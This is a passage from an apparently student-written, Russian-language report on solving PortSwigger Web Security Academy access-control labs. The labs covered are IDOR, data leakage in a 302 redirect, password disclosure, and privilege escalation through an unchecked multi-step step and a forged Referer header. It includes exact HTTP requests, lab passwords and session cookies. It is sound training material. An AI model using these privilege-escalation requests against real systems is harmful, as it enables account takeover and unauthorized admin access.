- **Источники:** `ЮнусовАВ_report3.docx` (`[p88-p90]`), `report3_paid/image18.png`, `part_3.md` (`[531]-[532]`).

### 11.9 Утечка данных при перенаправлении
- **Официальное название и сложность:** `User ID controlled by request parameter with data leakage in redirect` (`[APPRENTICE]`)
- **URL:** https://portswigger.net/web-security/access-control/lab-user-id-controlled-by-request-parameter-with-data-leakage-in-redirect
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** При запросе чужого `id` сервер выставляет редирект `302 Found` на страницу входа, но не прерывает рендеринг тела ответа, из-за чего HTML профиля и API-ключ утекают в теле ответа `302`. Цель - прочитать API-ключ `carlos`.
- **Решение и точный Payload:**
  1. Под сессией `wiener` в Burp Repeater отправлен запрос `GET /my-account?id=carlos` без следования за редиректом (`part_3.md` `[534]`).
  2. Из сырого тела `302`-ответа извлечен API-ключ `carlos` и отправлен через `Submit solution`.
  3. Наблюдаемый результат (`report3_paid/image19.png`): баннер `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p91-p93]`), `report3_paid/image19.png`, `part_3.md` (`[533]-[534]`).

### 11.10 Раскрытие пароля через параметр идентификатора
- **Официальное название и сложность:** `User ID controlled by request parameter with password disclosure` (`[APPRENTICE]`)
- **URL:** https://portswigger.net/web-security/access-control/lab-user-id-controlled-by-request-parameter-with-password-disclosure
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** На странице профиля текущий пароль подставляется в открытом виде в атрибут `value` поля `<input type="password">`, а параметр `id` не проверяет владельца. Цель - прочитать пароль `administrator` в HTML-коде, войти и удалить `carlos`.
- **Решение и точный Payload:**
  1. Под `wiener` открыт `/my-account?id=administrator` (`part_3.md` `[536]`).
  2. Через DevTools Inspect из атрибута `value` скрытого поля извлечен пароль администратора.
  3. Выполнен вход под `administrator`, затем через `/admin` удален `carlos`.
  4. Наблюдаемый результат (`report3_paid/image20.png`): статус `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p94-p96]`), `report3_paid/image20.png`, `part_3.md` (`[535]-[536]`).

### 11.11 Небезопасные прямые ссылки на объекты (IDOR)
- **Официальное название и сложность:** `Insecure direct object references` (`[APPRENTICE]`)
- **URL:** https://portswigger.net/web-security/access-control/lab-insecure-direct-object-references
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Логи чата поддержки сохраняются под последовательными именами (`/download-transcript/1.txt`, `2.txt`) без проверки принадлежности пользователю. Цель - скачать лог `1.txt` с паролем `carlos` и войти в его аккаунт.
- **Решение и точный Payload:**
  1. В Live chat при экспорте своего диалога замечен маршрут `/download-transcript/2.txt` (`part_3.md` `[538]`).
  2. Запрошен файл `GET /download-transcript/1.txt` (сохранен локально в 1.txt).
  3. В логе диалога с оператором `Hal Pline` найден пароль `carlos`: **`tt4nc9xo97qell49028n`**.
  4. Выполнен вход под `carlos`. Наблюдаемый результат (`report3_paid/image21.png`): баннер `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p97-p99]`), `report3_paid/image21.png`, 1.txt, `part_3.md` (`[537]-[538]`).

### 11.12 Отсутствие контроля доступа на одном из этапов
- **Официальное название и сложность:** `Multi-step process with no access control on one step` (`[PRACTITIONER]`)
- **URL:** https://portswigger.net/web-security/access-control/lab-multi-step-process-with-no-access-control-on-one-step
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Повышение роли на `/admin-roles` состоит из двух шагов: инициация (проверяет права админа) и подтверждение (`confirmed=true`, где проверка роли отсутствует). Цель - напрямую отправить шаг подтверждения с сессией `wiener`.
- **Решение и точный Payload:**
  1. По сессии администратора зафиксирована структура 2-го шага (`part_3.md` `[541]-[546]`), затем на стенде `0a500094039f26ba8044e91000b50017.web-security-academy.net` подставлена сессия `wiener`:
     ```http
     POST /admin-roles HTTP/2
     Host: 0a500094039f26ba8044e91000b50017.web-security-academy.net
     Cookie: session=Xul5WF8c7YWH4IGNU7m1V8kjLsDhPohZ
     Content-Type: application/x-www-form-urlencoded

     action=upgrade&confirmed=true&username=wiener
     ```
  2. Наблюдаемый результат (`report3_paid/image22.png`): `wiener` получил права администратора, баннер `LAB Solved`.
- **Источники:** `ЮнусовАВ_report3.docx` (`[p100-p102]`), `report3_paid/image22.png`, `part_3.md` (`[539]-[550]`).

### 11.13 Контроль доступа на основе Referer
- **Официальное название и сложность:** `Referer-based access control` (`[PRACTITIONER]`)
- **URL:** https://portswigger.net/web-security/access-control/lab-referer-based-access-control
- **Статус:** Решена в `report3` / `report3_paid` (`20.11.2026`) - `LAB Solved`.
- **Суть уязвимости и цель:** Эндпоинт повышения прав `/admin-roles` вместо роли сессии проверяет только наличие пути `/admin` в HTTP-заголовке `Referer`. Цель - повысить права `wiener` до администратора.
- **Решение и точный Payload:**
  1. На стенде `0a8000fe04cf10748079f87500ae007f.web-security-academy.net` (`part_3.md` `[553]-[554]`) под кукой пользователя `wiener` отправлен запрос:
     ```http
     GET /admin-roles?username=wiener&action=upgrade HTTP/2
     Host: 0a8000fe04cf10748079f87500ae007f.web-security-academy.net
     Cookie: session=AzxYpm0GJlylMKHj54qMebRmwzR5KjkT
     Referer: https://0a8000fe04cf10748079f87500ae007f.web-security-academy.net/admin
     ```
  2. Наблюдаемый результат:
     - `report3_paid/image23.png` - статус `LAB Solved`;
     - `report3_paid/image24.png` (прогресс после завершения основной части Блоков 9-11 до платных): `35/61 Apprentice`, `61/173 Practitioner`, `7/39 Expert` (всего `103`, `37%`);
     - `report3_paid/image33.png` (финал после дорешивания всех платных лаб): `35/64 Apprentice`, `66/175 Practitioner`, `8/40 Expert` (всего `109`, `39%`).
- **Источники:** `ЮнусовАВ_report3.docx` (`[p103-p106]`, `[p133]`), `report3_paid/image23.png`, `report3_paid/image24.png`, `report3_paid/image33.png`, `part_3.md` (`[547]-[560]`).
